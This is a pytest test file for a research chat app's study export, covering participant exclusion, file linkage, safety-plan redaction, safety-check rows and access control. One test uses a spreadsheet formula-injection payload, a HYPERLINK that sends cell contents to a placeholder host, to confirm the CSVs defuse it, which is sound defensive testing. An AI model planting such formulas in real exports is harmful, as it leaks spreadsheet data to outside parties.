"""Leaving an account out of the study's data, and the study export
(services/study_export.py): who's in it, what each file holds, and the
generation.v1 rows for MindBench."""
import csv
import io
import json
import os
import zipfile
from pathlib import Path

import pytest
from conftest import start_exercise

from llm_chat.extensions import db
from llm_chat.models import (AuditLog, ChatTemplate, Conversation, ProviderFeatureFlags, ProviderPatient, User)
from llm_chat.services import participant_nav, test_participants
from llm_chat.services.generation import capture

httpx = capture.http_lib
# MindBench's schema, from a checkout beside this one or where the variable says.
MINDBENCH_SCHEMA = os.environ.get("MINDBENCH_GENERATION_SCHEMA", str(
    Path(__file__).resolve().parents[2] / "mindbench" / "mindbench-platform" / "packages" / "artifact-schemas"
    / "schemas" / "generation.v1.schema.json"))


@pytest.fixture
def study(design, make_user, login_as, v2, ai):
    """Two participants in the study, a test participant, and a demo account."""
    db.session.add(ProviderFeatureFlags(provider_id=design.provider.id, require_safety_plan=False))
    people = {}
    for name in ("pt-second", "pt-demo"):
        people[name] = make_user(name)
        db.session.add(ProviderPatient(provider_id=design.provider.id, patient_id=people[name].id))
    db.session.commit()
    for who in (design.patient, people["pt-second"], people["pt-demo"]):
        design.enroll(who)
    design.tester = test_participants.create(design.provider, "Test-pass-1234")
    db.session.commit()
    design.second, design.demo, design.ai = people["pt-second"], people["pt-demo"], ai
    return design


def send(client, conv, text, cid):
    resp = client.post(f"/api/conversation/{conv.id}/message", json={"message": text, "client_message_id": cid})
    return resp


def export(login_as, who):
    resp = login_as(who).get("/api/provider/study/export")
    assert resp.status_code == 200, resp.get_data(as_text=True)[:300]
    assert resp.headers["Content-Type"] == "application/zip"
    return zipfile.ZipFile(io.BytesIO(resp.data))


def table(z, name):
    return list(csv.DictReader(io.StringIO(z.read(name).decode("utf-8-sig"))))


def jsonl(z, name):
    return [json.loads(line) for line in z.read(name).decode("utf-8").splitlines()]


# ── Leaving out ──

def test_leaving_out_and_including_again_is_logged_and_shown(study, login_as):
    client = login_as(study.provider)
    url = f"/api/provider/study/participants/{study.demo.id}/leave-out"
    assert client.put(url, json={"reason": "  "}).status_code == 400
    assert client.put(url, json={"reason": "x" * 301}).status_code == 400
    assert client.put(url, json={"reason": "Demo account for the team"}).status_code == 200
    listed = {p["username"]: p for p in client.get("/api/provider/study/participants").get_json()["participants"]}
    assert listed["pt-demo"]["left_out"]["reason"] == "Demo account for the team"
    assert listed["pt"]["left_out"] is None
    # Nothing changes for the account itself.
    assert participant_nav.build(db.session.get(User, study.demo.id)).groups

    assert client.delete(url, json={}).status_code == 200
    assert client.delete(url, json={}).status_code == 409
    logs = AuditLog.query.filter(AuditLog.action.in_(["participant_left_out", "participant_included"])) \
        .order_by(AuditLog.id).all()
    assert [json.loads(a.details)["changes"]["reason"] for a in logs] == [
        [None, "Demo account for the team"], ["Demo account for the team", None]]


def test_only_your_own_participants_can_be_left_out(study, login_as, make_user):
    other = make_user("prov-other", role="provider")
    assert login_as(other).put(f"/api/provider/study/participants/{study.second.id}/leave-out",
                               json={"reason": "No"}).status_code == 404
    # Test participants are left out already.
    assert login_as(study.provider).put(f"/api/provider/study/participants/{study.tester.id}/leave-out",
                                        json={"reason": "No"}).status_code == 404


# ── The export ──

@pytest.fixture
def exported(study, login_as):
    """pt: two turns, the second after a busy provider was tried again.
    pt-second: a conversation from before 0.9.0 (no version). pt-demo:
    left out. The test participant: a conversation of its own."""
    client, conv = start_exercise(login_as, study, study.patient)
    send(client, conv, "I keep thinking about work.", "export-msg-0001")
    study.ai.respond = lambda n, body: (httpx.Response(503, json={"error": {"message": "busy"}}) if n == 2
                                        else f"reply {n}")
    send(client, conv, "It won't stop.", "export-msg-0002")
    study.ai.respond = lambda n, body: f"reply {n}"

    old_client, old = start_exercise(login_as, study, study.second)
    old.version_id = None
    db.session.commit()
    send(old_client, old, "From before versions.", "export-msg-0003")

    demo_client, demo = start_exercise(login_as, study, study.demo)
    send(demo_client, demo, "Demo text that must not be exported.", "export-msg-0004")
    login_as(study.provider).put(f"/api/provider/study/participants/{study.demo.id}/leave-out",
                                 json={"reason": "Demo account"})
    test_client, test_conv = start_exercise(login_as, study, study.tester)
    send(test_client, test_conv, "Test participant text.", "export-msg-0005")
    login_as(study.provider).put(f"/api/provider/chats/{study.chat.id}", json={"greeting_text": "Hello again."})
    study.conv, study.old = conv, old
    return export(login_as, study.provider)


def test_the_export_has_every_file(exported):
    assert sorted(exported.namelist()) == sorted([
        "README.txt", "manifest.json", "participants.csv", "enrollments.csv", "conversations.csv",
        "messages.csv", "generations.csv", "generations.jsonl", "instructions.jsonl", "requests.jsonl",
        "exercise_versions.csv", "exercise_versions.json", "study_changes.csv", "safety_checks.csv"])
    manifest = json.loads(exported.read("manifest.json"))
    assert manifest["format"] == "cloze.study-export.v1" and manifest["counts"]["participants_exported"] == 2


def test_participants_appear_by_id_and_left_out_accounts_without_their_words(study, exported):
    people = {(p["test_participant"], p["left_out"]): p for p in table(exported, "participants.csv")}
    assert len(table(exported, "participants.csv")) == 4
    demo = people[("False", "True")]
    assert (demo["left_out_reason"], demo["data_exported"]) == ("Demo account", "False")
    assert people[("True", "False")]["data_exported"] == "False"
    everything = b"".join(exported.read(n) for n in exported.namelist())
    for username in ("pt-second", "pt-demo", study.tester.username):
        assert username.encode() not in everything
    assert b"Demo text that must not be exported" not in everything
    assert b"Test participant text" not in everything
    uuids = {p["participant"] for p in table(exported, "participants.csv")}
    assert db.session.get(User, study.patient.id).participant_uuid in uuids


def test_conversations_and_messages_say_which_version_they_had(study, exported):
    convs = {c["conversation"].rsplit(":", 1)[1]: c for c in table(exported, "conversations.csv")}
    assert set(convs) == {str(study.conv.id), str(study.old.id)}
    assert convs[str(study.conv.id)]["version_at_start"] == str(study.conv.version_id)
    assert convs[str(study.old.id)]["version_at_start"] == ""
    assert convs[str(study.conv.id)]["participant_turns"] == "2"
    msgs = [m for m in table(exported, "messages.csv") if m["conversation"].endswith(f":{study.conv.id}")]
    assert [m["role"] for m in msgs] == ["user", "assistant", "user", "assistant"]
    assert msgs[0]["text"] == "I keep thinking about work."
    assert all(m["generation"] for m in msgs if m["role"] == "assistant")


def test_every_attempt_is_a_row_and_retries_are_linked(exported):
    gens = table(exported, "generations.csv")
    retried = [g for g in gens if g["status"] == "error"]
    assert len(retried) == 1 and retried[0]["is_selected"] == "False" and retried[0]["http_status"] == "503"
    assert any(g["retry_of"] == retried[0]["generation"] for g in gens)


def test_generation_rows_follow_generation_v1_and_link_up(study, exported):
    rows = jsonl(exported, "generations.jsonl")
    keys = {r["key"] for r in rows}
    # Only the conversation that started with a version.
    assert {r["conversation_key"].rsplit(":", 1)[1] for r in rows} == {str(study.conv.id)}
    users = [r for r in rows if r["purpose"] == "user"]
    targets = [r for r in rows if r["purpose"] == "target"]
    assert [u["prompt_text"] for u in users] == ["I keep thinking about work.", "It won't stop."]
    assert all(u["status"] == "scripted" for u in users) and len(targets) == 3
    for r in rows:
        assert {"key", "purpose", "status", "generated_at", "data_tier"} <= set(r)
        assert r["data_tier"] == "restricted" and r["generated_at"].endswith("Z")
        assert r["parent_key"] is None or r["parent_key"] in keys
    # The second participant turn follows the reply the first one got.
    assert users[1]["parent_key"] in {t["key"] for t in targets if t["is_selected"]}
    selected = [t for t in targets if t["is_selected"]]
    assert all(t["response_text"] for t in selected)
    # The instructions are written once, in instructions.jsonl, and named by sha256.
    instructions = {i["sha256"]: i for i in jsonl(exported, "instructions.jsonl")}
    assert all(t["system_prompt_text"] is None and t["system_prompt_sha256"] in instructions for t in targets)
    assert all(t["model"]["label"] == "test-model" for t in targets)
    assert all(t["model"]["served_model"] == "test-served" for t in selected)


def test_generation_rows_validate_against_mindbenchs_schema(exported):
    jsonschema = pytest.importorskip("jsonschema")
    if not os.path.exists(MINDBENCH_SCHEMA):
        pytest.skip("MindBench's generation.v1 schema isn't on this machine")
    schema = json.load(open(MINDBENCH_SCHEMA))
    row_schema = {**schema["$defs"]["generation"], "$defs": schema["$defs"]}
    validator = jsonschema.Draft202012Validator(row_schema, format_checker=jsonschema.FormatChecker())
    for row in jsonl(exported, "generations.jsonl"):
        errors = list(validator.iter_errors(row))
        assert not errors, (row["key"], [e.message for e in errors][:3])


def test_requests_are_rebuilt_as_they_were_sent_when_asked_for(study, login_as, exported):
    assert jsonl(exported, "requests.jsonl") == []   # none stored whole, none asked for
    resp = login_as(study.provider).get("/api/provider/study/export?requests=all")
    requests = jsonl(zipfile.ZipFile(io.BytesIO(resp.data)), "requests.jsonl")
    assert len(requests) == 3 and all(r["raw_request"] for r in requests)
    sent = [r for r in study.ai.requests if any(m["content"] == "It won't stop." for m in r["messages"])]
    assert requests[-1]["raw_request"] == sent[-1]


def test_a_participants_safety_plan_is_taken_out_of_the_instructions(study, login_as):
    from llm_chat.models import SafetyPlan
    db.session.add(SafetyPlan(patient_id=study.patient.id, status="active",
                              support_network=json.dumps([{"person": "Aunt Marguerite"}])))
    db.session.commit()
    client, conv = start_exercise(login_as, study, study.patient)
    send(client, conv, "Hello.", "plan-export-0001")
    assert "Aunt Marguerite" in conv.system_prompt_content
    for query in ("", "?requests=all"):
        z = zipfile.ZipFile(io.BytesIO(login_as(study.provider).get("/api/provider/study/export" + query).data))
        everything = b"".join(z.read(n) for n in z.namelist())
        assert b"Aunt Marguerite" not in everything
        assert b"left out of this export. sha256:" in z.read("instructions.jsonl")
    assert jsonl(z, "requests.jsonl")[0]["safety_plan_removed"] is True


def test_text_a_spreadsheet_would_run_is_defused_in_the_csvs(study, login_as):
    client, conv = start_exercise(login_as, study, study.patient)
    formula = '=HYPERLINK("https://x.example/?"&A1,"see")'
    send(client, conv, formula, "formula-0001")
    z = export(login_as, study.provider)
    texts = [m["text"] for m in table(z, "messages.csv")]
    assert "'" + formula in texts and formula not in texts
    assert formula in [r["prompt_text"] for r in jsonl(z, "generations.jsonl") if r["purpose"] == "user"]


def test_versions_and_study_changes_are_included(study, exported):
    versions = json.loads(exported.read("exercise_versions.json"))
    assert study.conv.version_id in {v["version"] for v in versions}
    assert all("content" in v and v["content"]["title"] == "Meet Sky" for v in versions)
    changes = table(exported, "study_changes.csv")
    assert any(c["action"] == "flow_chat_updated" for c in changes)
    assert all(c["target_type"] != "user" for c in changes)


def test_an_export_is_logged_and_ids_stay_the_same(study, login_as, exported):
    again = export(login_as, study.provider)
    assert ({p["participant"] for p in table(again, "participants.csv")}
            == {p["participant"] for p in table(exported, "participants.csv")})
    logs = AuditLog.query.filter_by(action="study_exported").all()
    assert len(logs) == 2 and json.loads(logs[0].details)["participants_exported"] == 2


def test_another_researcher_exports_nothing_of_yours(study, login_as, make_user, exported):
    other = make_user("prov-other", role="provider")
    z = export(login_as, other)
    assert table(z, "participants.csv") == [] and z.read("generations.jsonl") == b""
    assert login_as(study.patient).get("/api/provider/study/export").status_code in (302, 403)


# ── One participant's conversations, for their own request (#12) ──

def test_a_participants_conversations_come_without_the_instructions(study, login_as, make_user):
    client, conv = start_exercise(login_as, study, study.patient)
    send(client, conv, "My words.", "transcript-0001")
    resp = login_as(study.provider).get(f"/api/provider/study/participants/{study.patient.id}/transcripts")
    assert resp.status_code == 200 and resp.headers["Content-Type"].startswith("application/json")
    assert "attachment" in resp.headers["Content-Disposition"]
    data = json.loads(resp.data)
    assert data["export"]["participant_id"] == study.patient.username
    assert data["export"]["conversation_count"] == 1 and data["export"]["total_messages"] == 2
    [one] = data["conversations"]
    assert [m["role"] for m in one["messages"]] == ["user", "assistant"]
    assert one["messages"][0]["content"] == "My words." and one["messages"][0]["timestamp_utc"].endswith("Z")
    assert {"title", "flow_name", "created_at_epoch", "model"} <= set(one)
    # The instructions are study material: never in it.
    assert conv.system_prompt_content and conv.system_prompt_content[:200] not in resp.get_data(as_text=True)
    log = AuditLog.query.filter_by(action="participant_transcripts_exported").one()
    assert json.loads(log.details) == {"conversations": 1, "messages": 2}

    other = make_user("prov-other", role="provider")
    assert login_as(other).get(f"/api/provider/study/participants/{study.patient.id}/transcripts").status_code == 404
    assert login_as(study.patient).get(
        f"/api/provider/study/participants/{study.patient.id}/transcripts").status_code in (302, 403)


def test_safety_checks_are_exported_and_their_calls_stay_out_of_generation_v1(study, login_as, exported):
    from llm_chat.models import EscalationEvent, Generation, Message, SafetyCheck
    first = Message.query.filter_by(conversation_id=study.conv.id, role="user").order_by(Message.id).first()
    call = Generation(purpose="classifier", status="success", conversation_id=study.conv.id,
                      user_id=study.patient.id, model_label="Gemini 4 Hydrogen", provider_slug="google",
                      requested_api_model_id="gemini-4-hydrogen", attempt=1, is_selected=True)
    alert = EscalationEvent(event_type="safety_check", severity="warning", patient_id=study.patient.id,
                            provider_id=study.provider.id, description="Safety check")
    db.session.add_all([call, alert])
    db.session.flush()
    db.session.add(SafetyCheck(kind="message", conversation_id=study.conv.id, user_id=study.patient.id,
                               provider_id=study.provider.id, message_id=first.id, status="done", attempts=1,
                               mode="alert", prompt_sha256="a" * 64, classifier_generation_id=call.id,
                               escalation_event_id=alert.id,
                               level="suicidal_thoughts", categories="[]",
                               evidence=json.dumps([{"message_id": first.id, "text": "work", "found": True}]),
                               reason="A reason."))
    db.session.commit()
    z = export(login_as, study.provider)
    rows = table(z, "safety_checks.csv")
    assert len(rows) == 1 and rows[0]["level"] == "suicidal_thoughts" and rows[0]["kind"] == "message"
    assert rows[0]["participant"] and rows[0]["message"].endswith(f":msg:{first.id}")
    assert rows[0]["classifier_generation"].endswith(f":gen:{call.id}")
    # Each quote names its message by the export's key, so it joins to messages.csv.
    quote = json.loads(rows[0]["evidence"])[0]
    assert quote["message_id"] == rows[0]["message"] and quote["found"] is True
    assert quote["message_id"] in {m["message"] for m in table(z, "messages.csv")}
    assert rows[0]["alert"].endswith(f":alert:{alert.id}")
    assert any(g["purpose"] == "classifier" for g in table(z, "generations.csv"))
    assert all(g["purpose"] != "classifier" for g in jsonl(z, "generations.jsonl"))
    assert "safety_checks.csv" in z.read("README.txt").decode()


def test_the_export_never_loads_a_classifier_calls_text(study, login_as, exported, monkeypatch):
    from llm_chat.models import Generation
    from llm_chat.services import study_export
    from llm_chat.services.generation import record
    request, response = record.store_body("the classifier's request"), record.store_body('{"level": "none"}')
    db.session.add(Generation(purpose="classifier", status="success", conversation_id=study.conv.id,
                              user_id=study.patient.id, model_label="Gemini 4 Hydrogen", provider_slug="google",
                              requested_api_model_id="gemini-4-hydrogen", attempt=1, is_selected=True,
                              raw_request_sha256=request, response_sha256=response))
    db.session.commit()
    asked, bodies = set(), study_export.Export.bodies

    def spy(self, shas):
        shas = set(shas)
        asked.update(shas)
        return bodies(self, shas)
    monkeypatch.setattr(study_export.Export, "bodies", spy)
    export(login_as, study.provider)
    assert asked and not asked & {request, response}
